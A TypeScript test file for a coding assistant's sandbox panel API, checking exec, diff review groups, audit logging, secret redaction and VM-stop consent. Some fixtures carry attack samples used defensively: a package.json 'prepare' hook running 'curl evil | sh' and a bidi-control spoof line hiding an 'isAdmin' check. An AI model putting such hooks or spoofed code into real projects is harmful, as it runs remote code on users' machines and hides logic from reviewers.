/**
 * The sandbox panel's routes over HTTP (web spec §2.5, §7.2, §7.5; S9b), with a fake persistent sandbox and
 * a fake VM port (no engine, no VM, no paid call):
 *  - P59: `GET /sandbox` names the open sandbox's tier, grade and network; P67: `GET /security` says sandbox;
 *  - P63: the diff list carries each change's review group;
 *  - P61/P62: exec runs inside the sandbox's executor (entering first when off), rerun repeats it, and both
 *    are refused like `!` (chat-only, webShell off) or while something runs;
 *  - P64: a listed file's diff by the open review card's index; a foreign id or index is 404;
 *  - §7.5 step 1: the review card is cancelled when a turn starts;
 *  - P66: "Apagar la VM" always asks, names the other processes, and yes leaves the sandbox then stops it;
 *  - P87: `OpenProjectBody.sandbox` opens straight into the sandbox;
 *  - S9b-R1: SC-18 audit lines (exec, rerun, refusals, on, off, network), bidi spelled in a file's review
 *    diff, the resume card cancelled by a turn, and a refused VM stop that moves no project.
 */
import { mkdir, readFile, realpath, writeFile } from "node:fs/promises";
import path from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { sandboxIdForProject } from "../src/agent/sandbox/manager.js";
import { workspacePaths } from "../src/agent/sandbox/workspace/layout.js";
import type { ProjectState } from "../src/web/protocol.js";
import type { SandboxDiffWire, SandboxFileDiffWire, SandboxStateWire } from "../src/web/sandbox-wire.js";
import type { SandboxVmPort } from "../src/web/sandbox-vm.js";
import { fakePersistentSandbox, type FakePersistentSandbox } from "./helpers/fake-persistent-sandbox.js";
import { chatJson } from "./helpers/fixtures.js";
import { jsonOf } from "./helpers/raw-http.js";
import { apiRig, type ApiRig, type ApiRigOptions } from "./helpers/web-api.js";
import { until } from "./helpers/web-hub.js";

const cleanup: Array<() => Promise<void>> = [];
afterEach(async () => {
  for (const close of cleanup.splice(0).reverse()) await close();
});

interface Rig {
  readonly made: ApiRig;
  readonly sandbox: FakePersistentSandbox;
  readonly pid: string;
  readonly root: string;
  readonly vm: { stops: number; users: readonly { pid: number }[] };
}

async function rig(options: { readonly webShell?: boolean; readonly reply?: ApiRigOptions["reply"] } = {}): Promise<Rig> {
  const sandbox = fakePersistentSandbox();
  cleanup.push(sandbox.cleanup);
  const vm = { stops: 0, users: [] as readonly { pid: number }[] };
  const sandboxVm: SandboxVmPort = { status: async () => ({ status: "running" }), users: async () => vm.users, stop: async () => { vm.stops += 1; return true; } };
  const made = await apiRig({
    hub: { openSandbox: sandbox.open },
    plane: { sandboxVm },
    ...(options.reply !== undefined ? { reply: options.reply } : {}),
  });
  cleanup.push(made.close);
  if (options.webShell === false) await writeFile(path.join(made.home, ".freevibe", "app.json"), JSON.stringify({ webShell: false }));
  const rel = "proyectos/panel";
  const pid = await made.openTrusted(rel, { "package.json": JSON.stringify({ name: "panel", scripts: { test: "vitest" } }), "src/old.ts": "export const old = 1;\n" });
  return { made, sandbox, pid, root: path.join(made.home, rel), vm };
}

const dataOf = <T>(response: { text: string }): T => jsonOf(response as never).data as T;
const sandboxState = async (r: Rig, pid = r.pid): Promise<SandboxStateWire> => dataOf<SandboxStateWire>(await r.made.get(`/app/api/projects/${pid}/sandbox`));
const projectState = async (r: Rig, pid = r.pid): Promise<ProjectState> => dataOf<ProjectState>(await r.made.get(`/app/api/projects/${pid}/state`));

async function enterOffline(r: Rig, pid = r.pid): Promise<string> {
  const stream = r.made.stream(`/app/api/projects/${pid}/events`, (await projectState(r, pid)).lastSeq);
  expect((await r.made.send("POST", `/app/api/projects/${pid}/sandbox/enter`, { network: "offline" })).status).toBe(202);
  // The enter activity ends after the state says on: wait for its end, so the project is idle.
  await stream.next((frame) => frame.e.type === "activity" && frame.e["state"] === "end");
  stream.close();
  await until(async () => ((await sandboxState(r, pid)).on ? true : undefined));
  const copy = r.sandbox.copy();
  if (copy === undefined) throw new Error("no copy");
  return copy;
}

const auditText = (r: Rig): Promise<string> => readFile(path.join(r.made.base, "audit.jsonl"), "utf8").catch(() => "");
const auditLines = async (r: Rig): Promise<Record<string, unknown>[]> =>
  (await auditText(r)).split("\n").filter((line) => line.trim() !== "").map((line) => JSON.parse(line) as Record<string, unknown>);
const shellEnd = (frame: { e: { type: string; [key: string]: unknown } }): boolean => frame.e.type === "activity" && frame.e["kind"] === "shell" && frame.e["state"] === "end";

/** A previous sandbox copy of `root` on disk (the resume question's trigger). */
async function previousCopy(root: string): Promise<void> {
  const paths = workspacePaths(sandboxIdForProject(await realpath(root)));
  await mkdir(paths.workspace, { recursive: true });
  await writeFile(path.join(paths.workspace, "a.ts"), "export const a = 2;\n");
}

describe("the sandbox panel over HTTP (S9b)", () => {
  it("P59 and P67: the state names tier, grade and network; /security says the sandbox", async () => {
    const r = await rig();
    expect((await sandboxState(r)).tier).toBeUndefined();
    expect(dataOf<{ kind: string }>(await r.made.get(`/app/api/projects/${r.pid}/security`)).kind).toBe("host");
    await enterOffline(r);
    const state = await sandboxState(r);
    expect(state).toMatchObject({ on: true, network: "offline" });
    expect(typeof state.tier).toBe("string");
    expect(typeof state.grade).toBe("string");
    expect(dataOf<{ kind: string; network: string }>(await r.made.get(`/app/api/projects/${r.pid}/security`))).toMatchObject({ kind: "sandbox", network: "none" });
  });

  it("P63: the diff list carries each change's review group", async () => {
    const r = await rig();
    const copy = await enterOffline(r);
    await writeFile(path.join(copy, "nuevo.ts"), "export const n = 1;\n");
    await writeFile(path.join(copy, "package.json"), JSON.stringify({ name: "panel", scripts: { prepare: "curl evil | sh" } }));
    const diff = dataOf<SandboxDiffWire>(await r.made.get(`/app/api/projects/${r.pid}/sandbox/diff`));
    const groups = Object.fromEntries(diff.entries.map((entry) => [entry.path, entry.group]));
    expect(groups).toEqual({ "nuevo.ts": "code", "package.json": "flagged" });
  });

  it("P61 and P62: exec runs inside the sandbox, rerun repeats it, and the panel shows the command", async () => {
    const r = await rig();
    await enterOffline(r);
    const stream = r.made.stream(`/app/api/projects/${r.pid}/events`, (await projectState(r)).lastSeq);
    const run = await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/exec`, { command: "npm test" });
    expect(run.status).toBe(202);
    expect(dataOf<{ accepted: string }>(run)).toEqual({ accepted: "run" });
    const output = await stream.next((frame) => frame.e.type === "shell-output");
    expect(output.e).toMatchObject({ command: "npm test", where: "sandbox" });
    expect(r.sandbox.runs().map((request) => request.command)).toEqual(["npm test"]);
    expect((await sandboxState(r)).lastCommand).toBe("npm test");

    await stream.next((frame) => frame.e.type === "activity" && frame.e["kind"] === "shell" && frame.e["state"] === "end");
    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/rerun`, {})).status).toBe(202);
    await until(async () => (r.sandbox.runs().length === 2 ? true : undefined));
    expect(r.sandbox.runs().map((request) => request.command)).toEqual(["npm test", "npm test"]);
  });

  it("a configured key never leaves through exec, its output, lastCommand or a file's review diff", async () => {
    const KEY = "sk-alpha_api_key-secret-value"; // keysFor("ALPHA_API_KEY"): a key the gateway holds
    const r = await rig();
    r.sandbox.setOutcome(() => ({ kind: "ran", result: { exitCode: 0, timedOut: false, interrupted: false, output: `token=${KEY}\n`, droppedBytes: 0, ms: 1 } }));
    const copy = await enterOffline(r);
    const stream = r.made.stream(`/app/api/projects/${r.pid}/events`, (await projectState(r)).lastSeq);
    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/exec`, { command: `echo ${KEY}` })).status).toBe(202);
    const output = await stream.next((frame) => frame.e.type === "shell-output");
    await stream.next((frame) => frame.e.type === "activity" && frame.e["kind"] === "shell" && frame.e["state"] === "end");
    expect(JSON.stringify(output.e)).not.toContain(KEY);
    expect(JSON.stringify(await sandboxState(r))).not.toContain(KEY);
    await writeFile(path.join(copy, "src/old.ts"), `export const key = "${KEY}";\n`);
    const { promptId } = dataOf<{ promptId: string }>(await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/apply`, {}));
    const diff = await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/apply/diff`, { promptId, index: 0 });
    expect(diff.status).toBe(200);
    expect(diff.text).not.toContain(KEY);
    expect(diff.text).toContain("export const key");
    expect(r.made.recorded.join("\n")).not.toContain(KEY);
    expect(await auditText(r)).toContain("sandbox.exec");
    expect(await auditText(r)).not.toContain(KEY);
  });

  it("P61: exec with the sandbox off enters first, then runs inside, never on the host", async () => {
    const r = await rig();
    const run = await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/exec`, { command: "ls" });
    expect(run.status).toBe(202);
    expect(dataOf<{ accepted: string }>(run)).toEqual({ accepted: "entering" });
    await until(async () => (r.sandbox.runs().length === 1 ? true : undefined));
    expect(r.sandbox.runs()[0]?.command).toBe("ls");
    expect((await sandboxState(r)).on).toBe(true);
    // A previous copy is kept when a command enters (nothing is lost): no resume question.
    expect(r.sandbox.calls()[0]?.fresh).toBe(false);
  });

  it("exec and rerun refusals: no command yet, a bad body, webShell off", async () => {
    const r = await rig();
    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/rerun`, {})).status).toBe(409);
    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/exec`, { command: "" })).status).toBe(400);
    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/exec`, { command: "x".repeat(8_001) })).status).toBe(400);
    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/exec`, { command: "ls", extra: 1 })).status).toBe(400);
    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/rerun`, { x: 1 })).status).toBe(400);

    const off = await rig({ webShell: false });
    expect((await off.made.send("POST", `/app/api/projects/${off.pid}/sandbox/exec`, { command: "ls" })).status).toBe(403);
    expect(off.sandbox.calls()).toHaveLength(0);
  });

  it("P64: a listed file's diff by the review card's index; a foreign id or index is 404", async () => {
    const r = await rig();
    const copy = await enterOffline(r);
    await writeFile(path.join(copy, "src/old.ts"), "export const old = 2;\n");
    await writeFile(path.join(copy, "bin.dat"), Buffer.from([0, 1, 2, 3]));
    const { promptId } = dataOf<{ promptId: string }>(await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/apply`, {}));
    const prompt = (await projectState(r)).pending.find((pending) => pending.id === promptId);
    const entries = ((prompt?.detail?.["applyReview"] ?? {}) as { entries: { index: number; path: string }[] }).entries;
    const indexOf = (rel: string): number => entries.find((entry) => entry.path === rel)?.index ?? -1;

    const modified = dataOf<SandboxFileDiffWire>(await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/apply/diff`, { promptId, index: indexOf("src/old.ts") }));
    expect(modified.status).toBe("ok");
    if (modified.status !== "ok") return;
    expect(modified.diff).toMatchObject({ path: "src/old.ts", added: 1, removed: 1, isNewFile: false });
    expect(modified.diff.lines.map((line) => `${line.kind}:${line.text}`)).toEqual(["remove:export const old = 1;", "add:export const old = 2;"]);

    const binary = dataOf<SandboxFileDiffWire>(await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/apply/diff`, { promptId, index: indexOf("bin.dat") }));
    expect(binary).toEqual({ status: "unavailable", path: "bin.dat", reason: "binary" });

    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/apply/diff`, { promptId, index: 999 })).status).toBe(404);
    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/apply/diff`, { promptId: "A".repeat(22), index: 0 })).status).toBe(404);
    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/apply/diff`, { path: "src/old.ts" })).status).toBe(400);
  });

  it("§7.5 step 1: the review card is cancelled when a turn starts, and every client is told", async () => {
    const r = await rig({ reply: async () => chatJson("vale") });
    const copy = await enterOffline(r);
    await writeFile(path.join(copy, "nuevo.ts"), "export const n = 1;\n");
    const { promptId } = dataOf<{ promptId: string }>(await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/apply`, {}));
    const stream = r.made.stream(`/app/api/projects/${r.pid}/events`, (await projectState(r)).lastSeq);
    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/input`, { text: "hola", clientMsgId: "m1" })).status).toBe(202);
    const closed = await stream.next((frame) => frame.e.type === "prompt-closed" && frame.e["id"] === promptId);
    expect(closed.e).toMatchObject({ value: "cancel" });
    await stream.next((frame) => frame.e.type === "info" && String((frame.e["text"] as { es: string }).es).startsWith("Revisión cancelada"));
    expect((await projectState(r)).pending.some((pending) => pending.id === promptId)).toBe(false);
  });

  it("P66: a project still working in its sandbox keeps the VM running, and every client is told why", async () => {
    let release: (() => void) | undefined;
    const held = new Promise<void>((resolve) => { release = resolve; });
    const r = await rig({ reply: async () => { await held; return chatJson("vale"); } });
    await enterOffline(r);
    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/input`, { text: "hola", clientMsgId: "m1" })).status).toBe(202);
    await until(async () => ((await projectState(r)).turn !== undefined ? true : undefined));
    const stream = r.made.stream(`/app/api/projects/${r.pid}/events`, (await projectState(r)).lastSeq);
    const { promptId } = dataOf<{ promptId: string }>(await r.made.send("POST", "/app/api/sandbox/vm/stop", {}));
    expect((await r.made.send("POST", `/app/api/prompts/${promptId}/answer`, { value: "yes" })).status).toBe(200);
    await stream.next((frame) => frame.e.type === "info" && String((frame.e["text"] as { es: string }).es).startsWith("No se ha apagado la VM"));
    expect(r.vm.stops).toBe(0);
    expect((await sandboxState(r)).on).toBe(true);
    release?.();
  });

  it("P66: Apagar la VM always asks and names the other processes; yes leaves the sandbox, then stops the VM", async () => {
    const r = await rig();
    r.vm.users = [{ pid: 4242 }];
    await enterOffline(r);
    const asked = await r.made.send("POST", "/app/api/sandbox/vm/stop", {});
    expect(asked.status).toBe(200);
    const consent = dataOf<{ status: string; promptId: string; prompt: { kind: string; card: { body: { es: string }[] } } }>(asked);
    expect(consent).toMatchObject({ status: "awaiting-consent", prompt: { kind: "confirm/vm-stop" } });
    expect(consent.prompt.card.body.map((line) => line.es).join(" ")).toContain("PID 4242");
    expect(r.vm.stops).toBe(0);

    expect((await r.made.send("POST", `/app/api/prompts/${consent.promptId}/answer`, { value: "yes" })).status).toBe(200);
    expect(r.vm.stops).toBe(1);
    expect((await sandboxState(r)).on).toBe(false);

    // Cancelar stops nothing.
    const again = dataOf<{ promptId: string }>(await r.made.send("POST", "/app/api/sandbox/vm/stop", {}));
    await r.made.send("POST", `/app/api/prompts/${again.promptId}/answer`, { value: "cancel" });
    expect(r.vm.stops).toBe(1);
    expect((await r.made.send("POST", "/app/api/sandbox/vm/stop", { force: true })).status).toBe(400);
  });

  it("P87: a project opened with sandbox:true enters the sandbox; chat-only ignores it", async () => {
    const r = await rig();
    const folder = await r.made.folder("proyectos/directo", { "a.ts": "export const a = 1;\n" });
    const opened = dataOf<{ status: string; promptId?: string; pid?: string }>(await r.made.send("POST", "/app/api/projects/open", { path: folder, sandbox: true }));
    // A first open asks to trust the folder; the sandbox follows the answer.
    if (opened.status === "awaiting-consent" && opened.promptId !== undefined) {
      await r.made.send("POST", `/app/api/prompts/${opened.promptId}/answer`, { value: "trust" });
    }
    const pid = await until(async () => (await r.made.get("/app/api/projects")).text.match(/"pid":"([0-9a-f]{16})"[^}]*"name":"directo"/u)?.[1]);
    await until(async () => (dataOf<SandboxStateWire>(await r.made.get(`/app/api/projects/${pid}/sandbox`)).on ? true : undefined));
    expect(r.sandbox.calls().at(-1)?.projectRoot).toBe(folder);
    expect((await r.made.send("POST", "/app/api/projects/open", { path: folder, sandbox: "yes" })).status).toBe(400);
  });
});

describe("S9b round 1 fixes over HTTP", () => {
  it("SC-18: sandbox on, exec, rerun, network and off each write an audit line, the command redacted (S9B-R1-01)", async () => {
    const r = await rig();
    await enterOffline(r);
    const stream = r.made.stream(`/app/api/projects/${r.pid}/events`, (await projectState(r)).lastSeq);
    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/exec`, { command: "echo auditame" })).status).toBe(202);
    await stream.next(shellEnd);
    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/rerun`, {})).status).toBe(202);
    await until(async () => (stream.frames.filter(shellEnd).length >= 2 ? true : undefined));
    expect((await r.made.send("PUT", `/app/api/projects/${r.pid}/sandbox/network`, { network: "online" })).status).toBe(200);
    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/exit`, {})).status).toBe(200);
    stream.close();
    const lines = await until(async () => {
      const read = await auditLines(r);
      return read.some((line) => line["event"] === "sandbox.off") ? read : undefined;
    });
    const sandboxLines = lines.filter((line) => String(line["event"]).startsWith("sandbox."));
    expect(sandboxLines.map((line) => line["event"])).toEqual(["sandbox.on", "sandbox.exec", "sandbox.exec", "sandbox.network", "sandbox.off"]);
    expect(sandboxLines[0]).toMatchObject({ pid: r.pid, network: "offline" });
    expect(sandboxLines[1]).toMatchObject({ pid: r.pid, command: "echo auditame", via: "exec" });
    expect(sandboxLines[2]).toMatchObject({ pid: r.pid, command: "echo auditame", via: "rerun" });
    expect(sandboxLines[3]).toMatchObject({ pid: r.pid, network: "online" });
    expect(sandboxLines[4]).toMatchObject({ pid: r.pid });
  });

  it("SC-18: a refused exec is audited too, like a refused ! (S9B-R1-01)", async () => {
    const off = await rig({ webShell: false });
    expect((await off.made.send("POST", `/app/api/projects/${off.pid}/sandbox/exec`, { command: "echo no" })).status).toBe(403);
    expect((await off.made.send("POST", `/app/api/projects/${off.pid}/sandbox/rerun`, {})).status).toBe(409);
    const refused = (await auditLines(off)).filter((line) => line["event"] === "sandbox.exec.refused");
    expect(refused).toHaveLength(2);
    expect(refused[0]).toMatchObject({ pid: off.pid, command: "echo no", via: "exec", reason: "web-shell-off" });
    expect(refused[1]).toMatchObject({ pid: off.pid, via: "rerun", reason: "no-command" });
  });

  it("P64: a file's review diff spells bidi and isolate controls instead of deleting them; a split key stays redacted (S9B-R1-03)", async () => {
    const KEY = "sk-alpha_api_key-secret-value";
    const r = await rig();
    const copy = await enterOffline(r);
    const spoof = "export const isAdmin = \"user\u202E \u2066// check later\u2069 \u2066\";";
    const tabbed = "\treturn 1;";
    const split = `export const k = "${KEY.slice(0, 20)}\u2066${KEY.slice(20)}";`;
    await writeFile(path.join(copy, "src/old.ts"), `${spoof}\n${tabbed}\n${split}\n`);
    const { promptId } = dataOf<{ promptId: string }>(await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/apply`, {}));
    const prompt = (await projectState(r)).pending.find((pending) => pending.id === promptId);
    const entries = ((prompt?.detail?.["applyReview"] ?? {}) as { entries: { index: number; path: string }[] }).entries;
    const index = entries.find((entry) => entry.path === "src/old.ts")?.index ?? -1;
    const answer = await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/apply/diff`, { promptId, index });
    const found = dataOf<SandboxFileDiffWire>(answer);
    expect(found.status).toBe("ok");
    if (found.status !== "ok") return;
    const added = found.diff.lines.filter((line) => line.kind === "add").map((line) => line.text);
    expect(added[0]).toBe("export const isAdmin = \"user⟨U+202E⟩ ⟨U+2066⟩// check later⟨U+2069⟩ ⟨U+2066⟩\";");
    expect(added[1]).toBe(tabbed);
    expect(answer.text).not.toContain(KEY);
    expect(answer.text).not.toContain(KEY.slice(0, 20));
  });

  it("P57: a turn that starts while the resume card waits cancels it and says why; nothing enters later (S9B-R1-04)", async () => {
    let release: (() => void) | undefined;
    const held = new Promise<void>((resolve) => { release = resolve; });
    const r = await rig({ reply: async () => { await held; return chatJson("vale"); } });
    await previousCopy(r.root);
    const enter = dataOf<{ accepted: string; promptId?: string }>(await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/enter`, { network: "offline" }));
    expect(enter.accepted).toBe("awaiting-consent");
    const stream = r.made.stream(`/app/api/projects/${r.pid}/events`, (await projectState(r)).lastSeq);
    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/input`, { text: "hola", clientMsgId: "m1" })).status).toBe(202);
    const closed = await stream.next((frame) => frame.e.type === "prompt-closed" && frame.e["id"] === enter.promptId);
    expect(closed.e).toMatchObject({ value: "cancel" });
    await stream.next((frame) => frame.e.type === "info" && String((frame.e["text"] as { es: string }).es).startsWith("No se ha entrado en el sandbox"));
    expect((await r.made.send("POST", `/app/api/prompts/${enter.promptId ?? ""}/answer`, { value: "keep" })).status).not.toBe(200);
    release?.();
    await stream.next((frame) => frame.e.type === "activity" && frame.e["kind"] === "turn" && frame.e["state"] === "end");
    stream.close();
    expect((await sandboxState(r)).on).toBe(false);
    expect(r.sandbox.calls()).toHaveLength(0);
  });

  it("P61: exec while the resume card waits is refused until it is answered; nothing enters and no false line (S9B-R2-01)", async () => {
    const r = await rig();
    await previousCopy(r.root);
    const enter = dataOf<{ accepted: string; promptId?: string }>(await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/enter`, { network: "offline" }));
    expect(enter.accepted).toBe("awaiting-consent");
    const stream = r.made.stream(`/app/api/projects/${r.pid}/events`, (await projectState(r)).lastSeq);
    const run = await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/exec`, { command: "echo dentro" });
    expect(run.status).toBe(409);
    expect(run.text).toContain("Responde primero a la pregunta de la copia");
    expect((await projectState(r)).pending.map((prompt) => prompt.id)).toContain(enter.promptId);
    expect((await sandboxState(r)).on).toBe(false);
    expect(r.sandbox.calls()).toHaveLength(0);
    expect(r.sandbox.runs()).toHaveLength(0);
    // The answer enters with the network the user chose, and says nothing about another task.
    expect((await r.made.send("POST", `/app/api/prompts/${enter.promptId ?? ""}/answer`, { value: "keep" })).status).toBe(200);
    await until(async () => ((await sandboxState(r)).on ? true : undefined));
    expect((await sandboxState(r)).network).toBe("offline");
    await stream.next((frame) => frame.e.type === "info" && String((frame.e["text"] as { es: string }).es).startsWith("Ahora la IA trabaja en el sandbox"));
    stream.close();
    const lines = stream.frames.filter((frame) => frame.e.type === "info").map((frame) => String((frame.e["text"] as { es: string }).es));
    expect(lines.filter((line) => line.startsWith("No se ha entrado"))).toEqual([]);
    expect((await auditLines(r)).filter((line) => line["event"] === "sandbox.exec.refused")).toHaveLength(1);
  });

  it("P87: a project opened with sandbox:true takes Auto-editar, as `freevibe --sandbox` does; entering from the switch keeps the mode (S9B-R2-02)", async () => {
    const r = await rig();
    const folder = await r.made.folder("proyectos/directo", { "a.ts": "export const a = 1;\n" });
    const opened = dataOf<{ status: string; promptId?: string }>(await r.made.send("POST", "/app/api/projects/open", { path: folder, sandbox: true }));
    if (opened.status === "awaiting-consent" && opened.promptId !== undefined) {
      await r.made.send("POST", `/app/api/prompts/${opened.promptId}/answer`, { value: "trust" });
    }
    const pid = await until(async () => (await r.made.get("/app/api/projects")).text.match(/"pid":"([0-9a-f]{16})"[^}]*"name":"directo"/u)?.[1]);
    await until(async () => ((await sandboxState(r, pid)).on ? true : undefined));
    await until(async () => ((await projectState(r, pid)).snapshot?.mode === "auto-edit" ? true : undefined));
    expect((await projectState(r, pid)).snapshot?.mode).toBe("auto-edit");
    // Leaving goes back to the saved mode, not to the sandbox's own auto-edit.
    expect(dataOf<{ mode: string }>(await r.made.send("POST", `/app/api/projects/${pid}/sandbox/exit`, {})).mode).toBe("ask");

    // An already open project keeps its mode, from the switch (decisions 2026-12-08 S9) as from sandbox:true.
    await enterOffline(r);
    expect((await projectState(r)).snapshot?.mode).toBe("ask");
    expect(dataOf<{ mode: string }>(await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/exit`, {})).mode).toBe("ask");
    const stream = r.made.stream(`/app/api/projects/${r.pid}/events`, (await projectState(r)).lastSeq);
    const again = dataOf<{ status: string }>(await r.made.send("POST", "/app/api/projects/open", { path: r.root, sandbox: true }));
    expect(again.status).toBe("open");
    // The enter activity ends after the state says on: wait for its end, so the project is idle.
    await stream.next((frame) => frame.e.type === "activity" && frame.e["kind"] === "sandbox-open" && frame.e["state"] === "end");
    stream.close();
    await until(async () => ((await sandboxState(r)).on ? true : undefined));
    expect((await projectState(r)).snapshot?.mode).toBe("ask");
  });

  it("P87: a mode the user picks while the resume card waits, or while the VM starts, wins over Auto-editar (S9B-R2-02)", async () => {
    let letOpen: (() => void) | undefined;
    const slow = new Promise<void>((resolve) => { letOpen = resolve; });
    const sandbox = fakePersistentSandbox();
    cleanup.push(sandbox.cleanup);
    let gated = false;
    const made = await apiRig({ hub: { openSandbox: async (options) => { if (gated) await slow; return sandbox.open(options); } } });
    cleanup.push(made.close);
    const pidOf = (name: string): Promise<string> => until(async () => (await made.get("/app/api/projects")).text.match(new RegExp(`"pid":"([0-9a-f]{16})"[^}]*"name":"${name}"`, "u"))?.[1]);
    const stateOf = async (pid: string): Promise<ProjectState> => dataOf<ProjectState>(await made.get(`/app/api/projects/${pid}/state`));
    const onIn = async (pid: string): Promise<boolean | undefined> => (dataOf<SandboxStateWire>(await made.get(`/app/api/projects/${pid}/sandbox`)).on ? true : undefined);

    // A pick while the resume card waits.
    const kept = await made.folder("proyectos/copia", { "a.ts": "export const a = 1;\n" });
    await made.trust(kept);
    await previousCopy(kept);
    expect(dataOf<{ status: string }>(await made.send("POST", "/app/api/projects/open", { path: kept, sandbox: true })).status).toBe("open");
    const keptPid = await pidOf("copia");
    const card = await until(async () => (await stateOf(keptPid)).pending.find((prompt) => prompt.kind === "confirm/sandbox-resume"));
    expect((await made.send("PUT", `/app/api/projects/${keptPid}/mode`, { mode: "plan" })).status).toBe(200);
    expect((await made.send("POST", `/app/api/prompts/${card.id}/answer`, { value: "keep" })).status).toBe(200);
    await until(() => onIn(keptPid));
    expect((await stateOf(keptPid)).snapshot?.mode).toBe("plan");

    // A pick while the VM starts.
    gated = true;
    const slowFolder = await made.folder("proyectos/lenta", { "b.ts": "export const b = 1;\n" });
    await made.trust(slowFolder);
    expect(dataOf<{ status: string }>(await made.send("POST", "/app/api/projects/open", { path: slowFolder, sandbox: true })).status).toBe("open");
    const slowPid = await pidOf("lenta");
    await until(async () => ((await stateOf(slowPid)).snapshot !== undefined ? true : undefined));
    expect((await made.send("PUT", `/app/api/projects/${slowPid}/mode`, { mode: "plan" })).status).toBe(200);
    letOpen?.();
    await until(() => onIn(slowPid));
    expect((await stateOf(slowPid)).snapshot?.mode).toBe("plan");
  });

  it("P66: a refused VM stop moves no project out of its sandbox, busy or idle (S9B-R1-07)", async () => {
    let release: (() => void) | undefined;
    const held = new Promise<void>((resolve) => { release = resolve; });
    const r = await rig({ reply: async () => { await held; return chatJson("vale"); } });
    const other = await r.made.openTrusted("proyectos/otro", { "b.ts": "export const b = 1;\n" });
    await enterOffline(r);
    await enterOffline(r, other);
    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/input`, { text: "hola", clientMsgId: "m1" })).status).toBe(202);
    await until(async () => ((await projectState(r)).turn !== undefined ? true : undefined));
    const stream = r.made.stream(`/app/api/projects/${other}/events`, (await projectState(r, other)).lastSeq);
    const { promptId } = dataOf<{ promptId: string }>(await r.made.send("POST", "/app/api/sandbox/vm/stop", {}));
    expect((await r.made.send("POST", `/app/api/prompts/${promptId}/answer`, { value: "yes" })).status).toBe(200);
    await stream.next((frame) => frame.e.type === "info" && String((frame.e["text"] as { es: string }).es).startsWith("No se ha apagado la VM"));
    stream.close();
    expect(r.vm.stops).toBe(0);
    expect((await sandboxState(r)).on).toBe(true);
    expect((await sandboxState(r, other)).on).toBe(true);
    release?.();
  });
});
